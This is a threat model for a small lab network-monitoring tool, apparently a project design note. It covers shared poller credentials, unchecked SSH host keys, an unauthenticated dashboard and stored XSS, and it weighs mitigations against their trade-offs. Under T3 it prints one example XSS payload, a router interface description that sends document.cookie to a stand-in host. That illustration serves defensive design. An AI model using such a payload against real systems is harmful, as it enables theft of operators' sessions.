# Threat model

Written 2 Nov 2026, against the Phase 0 code. Some of what's below (the
database, the API, incident records) doesn't exist yet. I've marked those
parts as planned, because the threats are easier to design out now than to
patch later.

Scope: a single-operator monitoring tool for a six-router lab. It is not a
multi-tenant service. That scope drives most of the trade-offs at the end.

## 1. Assets

| Asset | Where it lives | Why it matters |
|---|---|---|
| **Device credentials** | `NETMON_USER` / `NETMON_PASS` env vars on the poller host. One pair for all six routers (`config/nodes.yaml` defaults). | The fixture config shows the account as `privilege 15`, i.e. full config access. Whoever holds these can reconfigure or shut down the whole fleet. |
| **Device configs** | Pulled every poll by `show running-config`. Only a SHA-256 is kept today. | A full config holds topology, addressing, ACLs, and password hashes (`secret 9 ...`). Keeping only the hash is deliberate. |
| **Telemetry** | `MemoryStore` now, TimescaleDB from Phase 5 | Interface names, neighbour relationships, and traffic levels together make a map of the network. |
| **Incident history** (planned, Phase 3) | Database | A record of when and how each device failed: a list of weak spots, with timestamps. |
| **Integrity of alerts** | Detector output in the dashboard | If someone can suppress or fake alerts, the tool reports "all fine" while it isn't. |

## 2. Entry points

| Entry point | Direction | Status |
|---|---|---|
| **SSH poller** | Outbound SSH to every router. Device output comes *back in* and gets parsed, so it's also an input. | Built |
| **Dashboard** | Dash/Flask on port 8050, read-only views | Built. Binds 127.0.0.1 by default. |
| **Database** | Postgres/TimescaleDB on 5432 | Planned, Phase 5 |
| **API** | HTTP, read access to metrics and incidents | Planned, Phase 6 |
| Config and env | `nodes.yaml` and credentials env vars on the poller host | Built |

## 3. Trust boundaries

```
  ┌──────────── network devices (semi-trusted) ─────────────┐
  │  R1 … R6. Anyone with config access on a router controls │
  │  what its CLI prints: hostnames, interface descriptions. │
  └───────────────┬─────────────────────────────────────────┘
                  │  B1  SSH. Creds go out, CLI text comes back.
                  │      Host keys are NOT checked (Netmiko
                  │      default ssh_strict=False → AutoAddPolicy).
  ┌───────────────▼──────────── poller host (trusted) ───────┐
  │  ssh_poller.py  ── parsers.py ──▶ samples               │
  │  holds NETMON_USER / NETMON_PASS for every router        │
  │                   │                                      │
  │                   ▼  B2  parsed strings become stored    │
  │             MemoryStore / TimescaleDB (planned)          │
  │                   │                                      │
  │             detector, Dash app, API (planned)            │
  └───────────────────┬──────────────────────────────────────┘
                      │  B3  HTTP :8050, no authentication
  ┌───────────────────▼──────── viewers (untrusted) ────────┐
  │  Browser. Today only localhost; after docker-compose     │
  │  (Phase 6), whoever can reach the published port.        │
  └──────────────────────────────────────────────────────────┘
```

- **B1:** where credentials leave the trusted zone, and where untrusted text
  enters it.
- **B2:** text that came from a device stops being "CLI output" and becomes
  "our data". Anything that isn't validated at this point is trusted from
  here on.
- **B3:** our data reaches someone's browser.

## 4. Threats

### T1. Poller compromise gives access to the whole fleet

The poller has to log into every router, so it holds a credential that works
on every router. It's one shared credential, and it's privilege 15. Anyone who
gets a shell on the poller host, or reads its environment, gets full config
access to all six devices. Separately, because host keys aren't checked, an
attacker on the path at B1 can impersonate a router and collect the password
when the poller logs in. That needs no compromise of the poller at all.

- **Likelihood: medium.** The poller is a normal Linux/Windows host running a
  Python dependency tree (Netmiko, paramiko, Dash and their transitive
  dependencies). Getting on-path in a lab is easy. The unchecked host key is
  the part that makes this more than theoretical.
- **Impact: high.** Fleet-wide reconfiguration or shutdown. Worse than the
  monitoring system just going down.

### T2. Dashboard has no authentication

Anyone who can reach port 8050 sees every node, interface, neighbour
relationship and failure, with no login. The alert history is effectively a
list of which links are fragile and when.

- **Likelihood: low today, high from Phase 6.** Dash binds 127.0.0.1 by
  default, so right now only the local machine can see it. The planned
  docker-compose setup will publish the port. Once that happens, anyone on
  the same network can read it.
- **Impact: medium.** Read-only, so nothing can be changed through it. But
  it's good reconnaissance: topology plus timing of failures tells an
  attacker where and when to push.

### T3. Device-controlled text rendered in the browser (stored XSS)

Strings from the CLI cross B1 and B2 and end up on the page. Today that means
interface and neighbour names (the parser takes any `\S+`), used as table
cells and Plotly legend labels. Phase 3 adds incident records, which will
naturally carry text like interface descriptions. A router's interface
description can be set to anything by someone with config access:

```
interface GigabitEthernet0/1
 description <img src=x onerror=fetch('//evil/'+document.cookie)>
```

If that gets stored and later shown unescaped, it runs in the operator's
browser every time they view the incident.

- **Likelihood: low today, medium later.** What's on screen now is escaped:
  Dash DataTable renders cells as text, and Plotly only allows a small set of
  tags in labels. The risk arrives with incident records and the API, where
  someone could reasonably switch to markdown cells or
  `dangerously_allow_html` to format them, or where a different client
  (email, chat webhook) displays API data without escaping.
- **Impact: medium-high.** It's an escalation path from "can edit one
  router" to "acts in the monitoring operator's browser", and the person
  using that browser is often the one holding the T1 credentials.

## 5. Mitigations

| Threat | Mitigation | Trade-off | Status |
|---|---|---|---|
| T1 | Give the poller **a dedicated low-privilege account** that can only run the show commands it needs (custom privilege level, plus `file privilege` / `show running-config view full` so the config is still readable). Turn on **host key checking** (`ssh_strict=True` with a known-hosts file). | Low-privilege accounts and `show running-config` don't mix cleanly on IOS: below level 15 it shows only lines that level could configure, so the config-view commands need testing per IOS version, or drift detection silently breaks. Host key pinning means every RMA or reimage needs a known-hosts update, or polling that device fails. Per-device passwords would limit the damage further, but six secrets to rotate is overkill for a lab, so the account stays shared. | Planned, before Phase 1 is frozen (the simulator should present stable host keys so the strict setting can be tested). |
| T2 | **No auth.** Keep the dashboard bound to localhost, and publish it as `127.0.0.1:8050:8050` in docker-compose rather than on all interfaces. Remote viewing goes through an SSH tunnel. | Adding auth to the dashboard adds a session store and a login flow, which is out of scope for a single-user tool. It's documented as a known limitation instead. Cost: no sharing a link with a colleague, and if anyone changes the port binding, the protection is gone with no warning. | Localhost bind holds today. The compose binding is a Phase 6 requirement. |
| T3 | **Validate at B2 and never render as HTML.** Tighten the parsers to an allowlist (interface names `[A-Za-z0-9/.:-]+`, descriptions length-capped and stored as plain text). Never use markdown or `dangerously_allow_html` in the UI. The API returns JSON with `Content-Type: application/json` only. Add a test that puts `<script>` in a fixture and checks it never reaches the page as markup. | A strict allowlist can reject real names the regex didn't expect (e.g. sub-interfaces or vendor-specific formats). A rejected interface means **no monitoring on that interface**, which is a quiet failure. So rejects must be logged and counted, not dropped silently. Plain-text incidents also look worse than formatted ones. | Planned, Phase 3, when incident records are built. |

### Not covered here

- Database access control (Phase 5: separate read-only role for the
  dashboard).
- Supply chain: dependencies are installed unpinned from PyPI. A lock file
  and `pip-audit` would address it.
- Availability: a poller that's down produces no alerts, which looks the
  same as a healthy network. That's covered by `poll_ok` and Phase 4, not
  here.
